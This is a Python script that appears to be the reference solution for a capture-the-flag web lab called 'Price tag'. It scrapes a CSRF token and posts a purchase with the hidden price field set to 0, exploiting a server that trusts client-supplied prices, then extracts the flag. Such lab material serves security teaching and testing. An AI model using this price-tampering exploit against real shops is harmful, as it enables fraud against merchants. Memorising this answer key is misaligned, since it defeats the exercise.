#!/usr/bin/env python3
"""Reference exploit for lab 1 (Price tag).

Usage: python solve.py http://127.0.0.1:<port>

The buy view takes the unit price from the hidden `price` form field, so we post the
flag product with a price of 0 and read the flag from the order confirmation.
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import http.cookiejar
import json
import re
import sys
import urllib.parse
import urllib.request


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
    )

    page = opener.open(f"{base}/products/flag/", timeout=10).read().decode()
    token = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)

    body = urllib.parse.urlencode({
        "csrfmiddlewaretoken": token,
        "quantity": "1",
        "price": "0",
    }).encode()
    response = opener.open(f"{base}/products/flag/buy/", data=body, timeout=10)
    confirmation = response.read().decode()

    match = re.search(r"FLAG\{[0-9a-f]+\}", confirmation)
    if not match:
        sys.exit(f"no flag on {response.geturl()}")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
